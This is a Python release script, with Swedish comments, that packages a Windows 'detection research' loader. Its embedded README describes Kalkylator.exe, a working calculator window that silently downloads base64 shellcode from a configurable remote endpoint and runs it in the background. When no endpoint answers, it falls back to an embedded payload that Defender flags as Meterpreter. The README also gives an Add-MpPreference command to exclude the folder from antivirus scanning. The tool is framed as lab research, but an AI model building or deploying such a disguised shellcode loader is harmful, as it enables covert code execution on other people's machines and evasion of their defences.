#!/usr/bin/env python3
"""Bygger release-paketet: exe-filen, endpoint.txt, Readme.txt och SHA256SUMS i en ZIP.

    python3 make_release.py                  # dist/northdetect-loader-<version>-win64.zip
    python3 make_release.py --reference      # dist/northdetect-loader-<version>-reference-win64.zip
"""

from __future__ import annotations

import argparse
import hashlib
import sys
import tempfile
import zipfile
from pathlib import Path

import build_loader

# Texterna är engelska: engelska är huvudspråket i projektet på GitHub.
README_TEXT = """NorthDetect Loader {version}
Windows Execution & Security Detection Research Tool

One Windows program, Kalkylator.exe. When it starts it opens a calculator
window that works: digits, the four operations, the display. At the same time
it asks a REST endpoint for its payload and runs it: Windows' own Calculator
opens in the background. When no endpoint answers, the demo payload that is in
the file runs instead, and Calculator opens all the same.

  Kalkylator.exe              the program
  endpoint.txt                the address it asks, one line
  Readme.txt                  this text
  SHA256SUMS                  the checksums of the first two files

THE PAYLOAD COMES FROM THE ENDPOINT ONLY WHEN THE ENDPOINT ANSWERS. That is
what the assignment is about, and the only way to see it is to start the
reference endpoint first.

The address is in endpoint.txt, next to the program. The program reads the
file at every start. Put any http:// or https:// address there that answers
with JSON:

  {{"payload": "<shellcode in base64>"}}

As shipped, the file holds http://127.0.0.1:8000/payload: the reference
endpoint on the same machine. For an endpoint on another machine, change the
line, for example to http://10.0.0.5:8000/payload. No new build is needed.
Without the file, the program asks the address it was built with. When the
address points at a machine that does not answer, Calculator comes a few
seconds later, when the program stops waiting.

To see the payload come from the endpoint:

1. Start the reference endpoint. It needs Python 3 and answers with the demo
   payload. On the same machine as the program, in a terminal:

     python endpoint_server.py

   Leave that window open. On another machine, give the address of that
   machine instead:

     python endpoint_server.py --host 10.0.0.5

2. Double-click Kalkylator.exe. Its calculator window opens.

3. Look at both windows. The endpoint's window shows a line for the request,
   127.0.0.1 GET /payload 200. Then Windows' own Calculator opens: that is the
   payload, shellcode fetched from the endpoint and run in the background.

Without that line the payload came from the file, not from the endpoint: check
the address in endpoint.txt and that the endpoint runs. The program itself says
nothing about which of the two ran.

Isolated lab environment only, or systems you have permission to test.

Microsoft Defender has found Trojan:Win64/Meterpreter.E in programs that hold
this demo payload, and removed them. This program holds it too. Add the folder
to Defender's exclusions before you unpack or run the files:

  Add-MpPreference -ExclusionPath C:\\labb

Check the files against SHA256SUMS before you run them. Read more in the
project's documentation on GitHub. A Swedish README is there too (README.sv.md).
"""

# Referenspaketet har ingen last. Det är till för den som tittar på och testar
# gränssnittet, och för gränssnittstestet (ui_probe.exe).
REFERENCE_TEXT = """NorthDetect Loader {version}: reference programs
Windows Execution & Security Detection Research Tool

The three windows that the builder makes, built without payload: no shellcode,
and no payload thread.

  Anteckningar-reference.exe      a text field with menus and a status bar
  Kalkylark-reference.exe         a table with a formula bar
  Kalkylator-reference.exe        a calculator that works
  ui_probe.exe                    checks the interface automatically

Check one program in a terminal:

  ui_probe.exe Anteckningar-reference.exe notes
  ui_probe.exe Kalkylark-reference.exe sheet
  ui_probe.exe Kalkylator-reference.exe calc

Every line that starts with PASS is a check that held. FAIL says what differed.
The last line gives the numbers. ui_probe refuses to start a program that
contains a payload.

Educational tool for an isolated lab. The documentation is in the project on GitHub.
"""

REFERENCE_NAMES = {skin: f"{Path(name).stem}-reference.exe"
                   for skin, name in build_loader.DEFAULT_NAMES.items()}

REFERENCE_HELP = {
    "en": "build the reference package: the programs without payload, plus the interface test",
    "sv": "bygg referenspaketet: programmen utan last, plus gränssnittstestet",
}


def digest(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def release(target_dir: Path, reference: bool = False, language: str = "en") -> Path:
    """Bygger programmen och packar dem. Returnerar sökvägen till ZIP-filen.

    Med reference=True blir det referenspaketet: de tre fönstren utan last, plus
    gränssnittstestet ui_probe.exe. Annars håller paketet bara Kalkylator.exe
    med endpoint.txt: programmet läser adressen i den filen, hämtar lasten när
    det startar och kör demolasten i filen om endpointen inte svarar. Varje steg
    skrivs med build_loader.report().
    """
    target_dir.mkdir(parents=True, exist_ok=True)
    kind = "-reference" if reference else ""
    archive_path = target_dir / f"northdetect-loader-{build_loader.__version__}{kind}-win64.zip"
    with tempfile.TemporaryDirectory(prefix="decoy-loader-release-") as work:
        work = Path(work)
        building = build_loader.TEXT[language]["building"]
        files = []
        if reference:
            for skin, name in REFERENCE_NAMES.items():
                build_loader.report("info", f"{building} {name}", language)
                files.append(build_loader.build(skin, work / name, reference=True))
            files.append(build_loader.build_probe(work / "ui_probe.exe"))
        else:
            build_loader.report("info", f"{building} {build_loader.ENDPOINT_NAME}", language)
            files.append(build_loader.build(build_loader.ENDPOINT_SKIN, work / build_loader.ENDPOINT_NAME,
                                            endpoint=build_loader.ENDPOINT_URL))
            (work / build_loader.ENDPOINT_FILE).write_text(build_loader.ENDPOINT_TEXT, encoding="ascii")
            files.append(work / build_loader.ENDPOINT_FILE)
        readme = work / "Readme.txt"
        readme.write_text((REFERENCE_TEXT if reference else README_TEXT).format(version=build_loader.__version__),
                          encoding="utf-8-sig")
        sums = work / "SHA256SUMS"
        sums.write_text("".join(f"{digest(path)}  {path.name}\n" for path in files), encoding="ascii")
        with zipfile.ZipFile(archive_path, "w", zipfile.ZIP_DEFLATED) as archive:
            for path in [*files, readme, sums]:
                archive.write(path, path.name)
    return archive_path


def main() -> int:
    language = build_loader.language_of(sys.argv[1:])
    parser = argparse.ArgumentParser(prog=Path(__file__).name, description=build_loader.help_text(language),
                                     formatter_class=build_loader.MenuFormatter)
    parser.add_argument("--reference", action="store_true", help=REFERENCE_HELP[language])
    parser.add_argument("--lang", choices=list(build_loader.TEXT), default="en",
                        help=build_loader.TEXT[language]["lang"])
    arguments = parser.parse_args()
    print(build_loader.banner(arguments.lang))
    try:
        archive_path = release(Path("dist"), reference=arguments.reference, language=arguments.lang)
    except build_loader.BuildError as error:
        build_loader.report_failure(error, arguments.lang)
        return 2
    build_loader.report_built(archive_path, arguments.lang)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
